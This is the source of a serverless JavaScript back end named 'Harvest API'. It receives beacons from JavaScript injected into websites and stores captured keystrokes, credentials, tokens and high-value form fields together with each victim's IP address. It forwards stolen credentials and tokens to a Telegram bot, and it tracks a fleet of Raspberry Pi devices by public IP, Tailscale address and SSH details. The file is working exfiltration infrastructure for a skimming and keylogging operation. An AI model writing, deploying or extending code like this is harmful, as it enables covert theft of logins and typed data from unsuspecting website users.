/**
 * Harvest API — collect + query + Pi heartbeats
 * Secrets: API_KEY, optional TG_TOKEN, TG_CHAT
 */

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type, X-Api-Key",
};

function json(data, status = 200) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json", ...CORS },
  });
}

function unauthorized() {
  return new Response("unauthorized", { status: 401, headers: CORS });
}

function auth(request, env) {
  const key =
    request.headers.get("x-api-key") ||
    new URL(request.url).searchParams.get("key");
  return key && env.API_KEY && key === env.API_KEY;
}

async function telegram(env, text) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: env.TG_CHAT, text: String(text).slice(0, 3500) }),
    });
  } catch (_) {}
}

export default {
  async fetch(request, env) {
    const url = new URL(request.url);
    const path = url.pathname;

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: CORS });
    }

    // ---- public collect (beacons from injected JS) ----
    if (path === "/collect" && request.method === "POST") {
      try {
        const body = await request.json();
        const ip = request.headers.get("cf-connecting-ip") || null;
        const type = body.type || "unknown";
        await env.DB.prepare(
          `INSERT INTO harvest (type, site, path, title, ref, ua, tid, pi, ip, ts, data)
           VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
        )
          .bind(
            type,
            body.site || null,
            body.path || null,
            body.title || null,
            body.ref || null,
            body.ua || null,
            body.tid || null,
            body.pi || null,
            ip,
            body.ts || Date.now(),
            JSON.stringify(body.data || {})
          )
          .run();

        // light dedupe note: identical key batches within short window still insert;
        // optional filter for empty keys
        if (type === "keys" && body.data && body.data.keys === "") {
          return new Response(null, { status: 204, headers: CORS });
        }

        if (
          type === "creds" ||
          type === "tokens" ||
          (type === "field" && body.data && body.data.high_value)
        ) {
          await telegram(
            env,
            `Harvest ${type}\npi=${body.pi || "?"}\nsite=${body.site || "?"}\n${JSON.stringify(body.data).slice(0, 500)}`
          );
        }

        return new Response(null, { status: 204, headers: CORS });
      } catch (e) {
        return json({ error: String(e) }, 400);
      }
    }

    // ---- Pi heartbeat ----
    if (path === "/heartbeat" && request.method === "POST") {
      if (!auth(request, env)) return unauthorized();
      try {
        const body = await request.json();
        const hostname = body.hostname || "unknown";
        const last_seen = body.ts || Date.now();
        await env.DB.prepare(
          `INSERT INTO pis (hostname, public_ip, tailscale_ip, ssh, status, last_seen, meta)
           VALUES (?, ?, ?, ?, ?, ?, ?)
           ON CONFLICT(hostname) DO UPDATE SET
             public_ip=excluded.public_ip,
             tailscale_ip=excluded.tailscale_ip,
             ssh=excluded.ssh,
             status=excluded.status,
             last_seen=excluded.last_seen,
             meta=excluded.meta`
        )
          .bind(
            hostname,
            body.public_ip || null,
            body.tailscale_ip || null,
            body.ssh || null,
            body.status || "online",
            last_seen,
            JSON.stringify(body)
          )
          .run();
        return json({ ok: true });
      } catch (e) {
        return json({ error: String(e) }, 400);
      }
    }

    // ---- authenticated API ----
    if (!auth(request, env)) return unauthorized();

    if (path === "/pis" && request.method === "GET") {
      const now = Date.now();
      const { results } = await env.DB.prepare(
        `SELECT * FROM pis ORDER BY last_seen DESC LIMIT 500`
      ).all();
      const rows = (results || []).map((p) => ({
        ...p,
        online: p.last_seen && now - Number(p.last_seen) < 90000,
      }));
      return json(rows);
    }

    if (path === "/query" && request.method === "GET") {
      const site = url.searchParams.get("site");
      const tid = url.searchParams.get("tid");
      const type = url.searchParams.get("type");
      const pi = url.searchParams.get("pi");
      const since = url.searchParams.get("since");
      const until = url.searchParams.get("until");
      const q = url.searchParams.get("q");
      const limit = Math.min(parseInt(url.searchParams.get("limit") || "200", 10), 1000);

      let sql = "SELECT * FROM harvest WHERE 1=1";
      const binds = [];
      if (site) {
        sql += " AND site LIKE ?";
        binds.push(`%${site}%`);
      }
      if (tid) {
        sql += " AND tid = ?";
        binds.push(tid);
      }
      if (type) {
        sql += " AND type = ?";
        binds.push(type);
      }
      if (pi) {
        sql += " AND pi = ?";
        binds.push(pi);
      }
      if (since) {
        sql += " AND ts >= ?";
        binds.push(Number(since));
      }
      if (until) {
        sql += " AND ts <= ?";
        binds.push(Number(until));
      }
      if (q) {
        sql += " AND (data LIKE ? OR site LIKE ? OR title LIKE ?)";
        const like = `%${q}%`;
        binds.push(like, like, like);
      }
      sql += " ORDER BY ts DESC LIMIT ?";
      binds.push(limit);

      const { results } = await env.DB.prepare(sql).bind(...binds).all();
      return json(results || []);
    }

    if (path === "/stats" && request.method === "GET") {
      const { results } = await env.DB.prepare(
        `SELECT type, site, pi, COUNT(*) as c FROM harvest
         GROUP BY type, site, pi ORDER BY c DESC LIMIT 100`
      ).all();
      return json(results || []);
    }

    if (path === "/health") {
      return json({ ok: true, ts: Date.now() });
    }

    return json({ service: "harvest-api", routes: ["/collect", "/heartbeat", "/pis", "/query", "/stats"] });
  },
};
